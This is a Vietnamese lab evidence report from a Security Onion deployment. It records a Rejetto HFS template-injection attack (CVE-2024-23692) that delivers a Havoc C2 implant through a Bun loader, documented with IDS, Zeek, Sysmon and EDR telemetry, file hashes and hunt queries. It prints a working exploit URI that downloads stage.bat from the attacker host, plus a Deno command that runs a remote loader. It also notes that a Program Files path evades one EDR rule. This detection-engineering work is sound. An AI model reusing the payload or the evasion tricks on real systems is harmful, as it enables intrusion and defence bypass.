# S7 — Bằng chứng đo được (2026-12-27)

Cửa sổ truy vấn: **2026-12-27 12:20:00Z – 12:55:00Z** (19:20–19:55 +07), sensor Security Onion 192.168.182.10.
Index theo ngày (ds-logs-*). Truy vấn ES chạy bằng so-elasticsearch-query trên sensor.

## 0. Mã bằng chứng (dùng trong doc-4.7)

| Mã | Nội dung | Mục |
|---|---|---|
| N1 | Suricata: ET WEB_SPECIFIC_APPS Rejetto HFS Template Injection (CVE-2024-23692) — 22 alert | §1 |
| N2 | zeek.http — 74 bản ghi, 22 request exploit | §2.1 |
| N3 | zeek.file — 74 bản ghi (size/md5) | §2.2 |
| N4 | Suricata: các rule tải file (SimpleHTTP banner, curl UA, Rejetto response, PE/.bin…) | §1 |
| N5 | Suricata: ET ATTACK_RESPONSE Havoc/Sliver TLS Certificate — 3 alert | §1, §3 |
| N6 | zeek.conn + zeek.ssl (.130→.100.1) | §3 |
| H1 | Sysmon process create — 138 (86 cmd, 49 curl, 3 bun) | §4 |
| H2 | Elastic Defend — 7 alert / 5 rule | §5 |
| H3 | Havoc client — 3 session (ảnh s7-02-havoc-sessions.png) | §3 |

## 1. Suricata — .ds-logs-suricata.alerts-so-*

Tổng **193** alert trong cửa sổ. Các rule chính:

| Rule | Số |
|---|---|
| ET INFO Python SimpleHTTP ServerBanner | 52 |
| ET HUNTING curl User-Agent to Dotted Quad | 49 |
| ET HUNTING Rejetto HTTP File Server Response | 22 |
| **ET WEB_SPECIFIC_APPS Rejetto HTTP File Server Template Injection (CVE-2024-23692)** | **22** |
| ET HUNTING SUSPICIOUS Dotted Quad Host MZ Response | 9 |
| ET INFO Executable Download from dotted-quad Host | 9 |
| ET INFO PE EXE or DLL Windows file download HTTP | 9 |
| ET MALWARE Terse alphanumeric executable downloader high likelihood of being hostile | 9 |
| **ET ATTACK_RESPONSE Havoc/Sliver Framework TLS Certificate Observed** | **3** |
| ET HUNTING Generic .bin download from Dotted Quad | 3 |

Thời điểm 3 alert Havoc-TLS: 12:34:59.792Z, 12:39:43.784Z, 12:51:48.795Z (nguồn 192.168.100.1 → đích 192.168.100.130).

## 2. Zeek — .ds-logs-zeek-so-*

| dataset | n | dataset | n |
|---|---|---|---|
| zeek.conn | 103 | zeek.ja4d | 6 |
| zeek.file | 74 | zeek.notice | 4 |
| zeek.http | 74 | zeek.dhcp | 3 |
| zeek.dns | 38 | zeek.ssl | 3 |
| zeek.weird | 26 | zeek.software | 1 |
| zeek.pe | 9 | zeek.x509 | 1 |

### 2.1. HTTP của chuỗi tấn công

Request exploit đi từ 192.168.100.1 → 192.168.100.130:80 (GET, 200), URI dạng:

    /?n=%0A&cmd=cmd+/c+curl.exe+-s+-o+C:\Users\windows\stage.bat+http://192.168.100.1:8080/stage.bat&search=%xxx%url%:%password%}{.exec|{.?cmd.}|timeout=15|out=abc.}{.?n.}{.?n.}RESULT:{.?n.}{.^abc.}===={.?n.}

Các mốc chính (UTC):

| Giờ | Hoạt động |
|---|---|
| 12:26:53 | request exploit đầu tiên chạy được (tải stage.bat) |
| 12:29:20–12:30:08 | loạt request thử (echo, type, dir, curl) |
| 12:33:58 | request dùng cmd /c powershell -enc (chế độ --ps) |
| 12:34:34 | request tải stage.bat — bị lặp **7 lần** (thiếu {.break.}) |
| 12:34:44 | tải bun.exe (162.563.160 B) từ 192.168.100.1:8080 |
| 12:34:53 | tải bun_loader.js, run_bun.bat; Sysmon thấy bun.exe chạy |
| 12:34:59 | tải demon.x64.bin (101.375 B); bắt đầu TLS tới C2 |
| 12:39:32–12:39:45 | chạy lại với bun.exe đặt ở C:\Program Files\Bun\ |
| 12:51:46–12:51:49 | chạy lại (lần 3) → thêm hai rule hành vi |

### 2.2. File (zeek.file)

| File | bytes | md5 (Zeek) | sha256 local (đối chiếu) |
|---|---|---|---|
| stage.bat | 293 | b96da9fa7feb1fa49bf7a306ccf24f16 | 57c245766c32463f40b6bc8973046f753e37ddb407bc51d3753f4d860561db7f |
| bun.exe | 162.563.160 | (null) | 19c7f6a954e07af88d7bd7dbdbef6fc8f77a361a2dbd0d11d96f45cb45d0734e |
| bun_loader.js | 1.458 | ee49cc06ec230face99a604236ba7b80 | 63e9ee28e1bff7b7a885afbdb36944dbfc368cef208ff68822b63ac7fa660613 |
| run_bun.bat (hiện tại) | 136 | c6da7f9c85dff5cad1bb4eb7109828ac | 4a54dd102f5482e5808d7ff49f67960c34ba49b8c8184e6ec4253ab1e3fd8be7 |
| run_bun.bat (bản cũ, không còn trong s7stage) | 132 | 548fc643eb720ee380e94e94567c241d | — |
| demon.x64.bin | 101.375 | 49175d7cd86f3cddf31235375e5678eb | cc34518ef49518635bd4786c283824455e7a2b81b2c320e9dfe4ceac3d49a705 |

**Bug đã sửa:** template exploit kiểu verylazytech thiếu {.break.} → HFS xử lý chuỗi search nhiều lần trong một request.
Đo được 7 lần tải stage.bat ở 12:29:57 và 12:34:34; cửa sổ 15 phút kết thúc ~11:31Z (11:16–11:31Z) có 14 cmd.exe + 7 deno.exe (xem §8).
Sau khi thêm {.break.}: 1 request = 1 tiến trình.

## 3. C2 (Havoc)

- zeek.conn từ 192.168.100.130 → 192.168.100.1: **54** kết nối, port **8080 = 52**, port **443 = 2**
  (RSTO lúc 12:34:59.724Z, 12:39:43.725Z; kết nối 12:51 còn mở nên chưa có bản ghi).
- zeek.ssl: 3 bản ghi (12:34:59.738Z, 12:39:43.737Z, 12:51:48.726Z), nguồn 192.168.100.130, SNI null (kết nối theo IP).
- Suricata bắt chứng chỉ TLS của Havoc: 3 alert (xem §1).
- Host: Get-NetTCPConnection → 192.168.100.1:443 ← 192.168.100.130:53370 ESTABLISHED.
- Havoc client (ảnh s7-02-havoc-sessions.png): 3 session:

| ID | External | Internal | User | Computer | Process | PID |
|---|---|---|---|---|---|---|
| 4baa9496 | 172.22.64.1 | 192.168.182.130 | windows | DESKTOP-A0IFTCS | bun.exe | 15180 |
| 222d40a6 | 172.22.64.1 | 192.168.182.130 | windows | DESKTOP-A0IFTCS | bun.exe | 13236 |
| 3aad3364 | 172.22.64.1 | 192.168.182.130 | windows | DESKTOP-A0IFTCS | bun.exe | 16880 |

External = 172.22.64.1 vì kết nối đi qua portproxy của host (NAT WSL); Internal = IP nạn nhân.

## 4. Sysmon — .ds-logs-windows.sysmon_operational-*

Trong cửa sổ: **138** sự kiện Process Create (event.code 1) khớp bộ lọc (cmd.exe 86, curl.exe 49, bun.exe 3).

bun.exe (3 lần):

    12:34:53  "C:\Users\windows\bun.exe"  run "C:\Users\windows\bun_loader.js"          (parent cmd.exe)
    12:39:39  "C:\Program Files\Bun\bun.exe"  run "C:\Users\windows\bun_loader.js"     (parent cmd.exe)
    12:51:46  "C:\Program Files\Bun\bun.exe"  run "C:\Users\windows\bun_loader.js"     (parent cmd.exe)

Thêm (cùng cửa sổ): **86/86** `cmd.exe` có parent `hfs.exe` và `user.name: windows` — ví dụ `"C:\Windows\System32\cmd.exe" /c whoami` (12:28:05.666Z), `cmd /c echo hi` (12:29:49Z), `cmd /c curl.exe -s -o C:\Users\windows\stage.bat …`; `bun.exe` có parent `cmd.exe`. Host `Get-NetTCPConnection`: 192.168.100.1:443 ← 192.168.100.130:53370 ESTABLISHED.

## 5. Elastic Defend — 7 alert trong cửa sổ

| Giờ (UTC) | Rule | event.code | executable |
|---|---|---|---|
| 12:33:58 | Suspicious PowerShell Execution | behavior | powershell.exe (từ chế độ --ps) |
| 12:34:58 | Shellcode API behavior from a signed module | behavior | C:\Users\windows\bun.exe |
| 12:35:01 | Windows.Trojan.Generic | memory_signature | C:\Users\windows\bun.exe |
| 12:39:45 | Windows.Trojan.Generic | memory_signature | C:\Program Files\Bun\bun.exe |
| 12:51:47 | Execution from Suspicious Stack Trailing Bytes | behavior | C:\Program Files\Bun\bun.exe |
| 12:51:47 | Library Loaded via a CallBack Function | behavior | C:\Program Files\Bun\bun.exe |
| 12:51:49 | Windows.Trojan.Generic | memory_signature | C:\Program Files\Bun\bun.exe |

Quan sát:

- Rule **Shellcode API behavior from a signed module** (id 947ad28a…) **không** bắn khi bun.exe nằm dưới
  c:\program files\* (rule loại trừ protection_provenance_path). Ở lần 12:39 chỉ còn memory_signature.
- Rule Windows.Trojan.Generic (memory scan trên shellcode Demon) vẫn bắn; event.type ["info","start","allowed"]
  → detect, không chặn (C2 vẫn ESTABLISHED).
- Lần 12:51 xuất hiện thêm 2 rule hành vi (callback / stack trailing bytes) — không né được bằng đường dẫn.
- Token của HFS **không** ghi được C:\Program Files (thử tạo file → fail); muốn đặt Bun vào đó phải có admin.

## 6. Ảnh

- s7-01-havoc-listener.png — cấu hình listener: Hosts = 192.168.100.1, PortBind/PortConn = 443, bind 0.0.0.0.
- s7-02-havoc-sessions.png — Havoc client, 3 session bun.exe.

## 7. Truy vấn hunt (Kibana / SOC Hunt)

    event.dataset: zeek.http and source.ip: 192.168.100.1 and destination.ip: 192.168.100.130
    event.dataset: zeek.http and http.uri: "*exec*" and destination.ip: 192.168.100.130
    event.dataset: zeek.conn and source.ip: 192.168.100.130 and destination.ip: 192.168.100.1 and destination.port: 443
    rule.name: "ET WEB_SPECIFIC_APPS Rejetto HTTP File Server Template Injection (CVE-2024-23692)"
    rule.name: "ET ATTACK_RESPONSE Havoc/Sliver Framework TLS Certificate Observed"
    event.dataset: zeek.file and client.ip: 192.168.100.130
    event.module: endpoint and event.kind: alert

## 8. Deno (lần thử trước khi chuyển sang Bun)

- Sysmon: **7** tiến trình `deno.exe` lúc 11:28:44.006Z–11:28:56.313Z, command line
  `"C:\Users\windows\deno.exe" run --allow-net --allow-ffi http://192.168.100.1:8080/loader.js`.
- Elastic Defend: **7** alert `Suspicious JavaScript Execution via Deno` (rule.id ff18d24b…),
  11:28:50.662Z–11:28:56.968Z, `event.type: ["info","allowed"]` (detect, không chặn).
- Cửa sổ 15 phút kết thúc ~11:31Z (11:16–11:31Z): Sysmon có **14** `cmd.exe` + **7** `deno.exe`
  (stage cũ chạy lặp do thiếu `{.break.}`; lý do chuyển sang Bun là 7 alert của rule Deno).
- Đây là giai đoạn trước khi đổi runtime sang Bun (từ 12:34Z); cửa sổ đo chính (12:20–12:55Z) không gồm 11:28Z
  nên bảng 7 alert ở §5 không có rule Deno.
- Cả ngày 27/12: **265** alert endpoint — 95 Unbacked Shellcode from Unsigned Module, 36 Suspicious PowerShell
  Execution, 28 Windows API via a CallBack Function, 10 Windows.Trojan.Generic, 10 Windows.Trojan.Metasploit,
  8 Library Loaded via a CallBack Function, 8 Shellcode API behavior from a signed module, 7 Shellcode Fluctuation
  via CallBack, 7 Suspicious JavaScript Execution via Deno, …
